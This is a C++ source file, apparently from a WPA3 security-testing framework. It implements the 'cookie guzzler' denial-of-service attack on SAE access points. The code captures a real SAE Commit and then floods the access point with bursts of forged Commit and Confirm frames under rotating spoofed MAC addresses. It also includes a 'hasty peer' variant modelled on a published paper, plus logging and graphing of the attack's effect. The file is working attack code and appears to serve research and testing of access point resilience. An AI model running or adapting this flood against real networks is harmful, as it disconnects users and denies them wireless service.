#include "attacks/DoS_hard/cookie_guzzler/cookie_guzzler.h"
#include <chrono>
#include <random>
#include <string>
#include <thread>
#include <unistd.h>
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "config/RunStatus.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "interrupt.h"
#include "logger/log.h"
#include "observer/resource_checker.h"
#include "observer/station_counter.h"
#include "observer/tshark_wrapper.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"

using namespace std;
using namespace chrono;

namespace wpa3_tester::cookie_guzzler {
void run_hasty_peer(const int fd, const sockaddr_ll &sock_addr, const int attack_time_sec, const size_t burst_size,
	const size_t frames_per_second_limit, const MacAddr &ap_mac, const string &att_mac,
	const sae_helper::SAEPair &sae_params) {
	// Match paper Listing 4: each burst sends equal counts of Confirm then Commit
	// frames with the same source MAC, and picks a nonzero Confirm token from a
	// small list of random 32-byte values.
	constexpr size_t CONFIRM_TOKEN_COUNT = 20;
	const size_t token_len = sae_defs::group_params.at(sae_defs::P256).scalar_len;
	mt19937 rng(random_device{}());
	uniform_int_distribution<unsigned int> byte_dist(0, 255);
	uniform_int_distribution<size_t> token_dist(0, CONFIRM_TOKEN_COUNT - 1);
	vector<vector<uint8_t>> confirm_tokens(CONFIRM_TOKEN_COUNT, vector<uint8_t>(token_len));
	for(auto &token: confirm_tokens) {
		for(auto &byte: token) { byte = static_cast<uint8_t>(byte_dist(rng)); }
		if(token[0] == 0) {
			token[0] = 1; // keep token nonzero like paper's captured confirms
		}
	}
	long long counter = 0;
	long long next_log = 0;
	const size_t total_burst_frames = burst_size * 2;
	const auto end_time = steady_clock::now() + seconds(attack_time_sec);
	while(steady_clock::now() < end_time) {
		if(g_interrupted) { throw interrupted_err("cookie_guzzler hasty loop"); }
		const auto burst_start = steady_clock::now();
		// all Commit/Confirm frames in one burst share the same source MAC
		const MacAddr current_mac(firmware::get_rotating_ath_masker_mac(att_mac));
		const auto commit = sae_helper::make_sae_commit(ap_mac, current_mac, sae_params);
		const auto confirm = sae_helper::make_sae_confirm(ap_mac, current_mac, confirm_tokens[token_dist(rng)]);
		// Listing 4 sends Confirm burst first, then Commit burst.
		for(size_t i = 0; i < burst_size; ++i) {
			sendto(fd,
				confirm.data(),
				confirm.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock_addr),
				sizeof(sock_addr));
		}
		for(size_t i = 0; i < burst_size; ++i) {
			sendto(fd,
				commit.data(),
				commit.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock_addr),
				sizeof(sock_addr));
		}
		const auto target = microseconds(total_burst_frames * 1'000'000 / frames_per_second_limit);
		if(const auto elapsed = steady_clock::now() - burst_start; elapsed < target) {
			this_thread::sleep_for(target - elapsed);
		}
		counter += static_cast<long long>(total_burst_frames);
		if(counter >= next_log) {
			log(LogLevel::DEBUG, "Packets sent: {}", counter);
			next_log += 10 * static_cast<long long>(total_burst_frames);
		}
	}
	log(LogLevel::INFO, "Done. Total packets sent: {}", counter);
}

void run_attack(RunStatus &rs) {
	const ActorPtr ap = rs.get_actor("ap");
	const ActorPtr attacker = rs.get_actor("attacker");
	const auto &att_cfg = rs.config().at("attack_config");
	const string variant = att_cfg.at("variant");
	const bool hasty = variant == "hasty_peer";
	const ActorPtr gc = rs.get_actor("get_commit");
	const optional<sae_helper::SAEPair> sae_params =
		get_commit_values(rs, gc.get(SK::iface), attacker.get(SK::iface), ap.get(SK::ssid), ap.get(SK::mac), 30);
	if(!sae_params.has_value()) { throw run_err("SAE Commit capture failed"); }
	const MacAddr ap_mac = ap.get(SK::mac);
	const string att_mac = attacker.get(SK::mac);
	const size_t burst_size = att_cfg.at("burst_size").get<size_t>();
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(attacker.get(SK::iface));
	log(LogLevel::INFO, "SAE Commit captured, variant={}", variant);
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	// MAC rotates every burst - new unique source MAC per burst
	const int attack_time_sec = att_cfg.at("attack_time_sec");
	const size_t frames_per_second_limit = att_cfg.at("frames_per_second_limit");
	if(hasty) {
		run_hasty_peer(
			fd, sock_addr, attack_time_sec, burst_size, frames_per_second_limit, ap_mac, att_mac, sae_params.value());
	} else {
		dos_helpers::timed_burst(
			fd, sock_addr, attack_time_sec, burst_size, frames_per_second_limit, [&]() -> optional<frame_raw_t> {
				const MacAddr current_mac(firmware::get_rotating_ath_masker_mac(att_mac));
				return optional{ sae_helper::make_sae_commit(ap_mac, current_mac, sae_params.value()) };
			});
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	close(fd);
	ap->disconnect();
}

void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::tshark::tshark_graph(rs, "client", elements, "", "udp.srcport == 1234 && udp.dstport == 5201  ");
	observer::station_counter::create_station_graph(rs, "ap", elements);
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
}
}
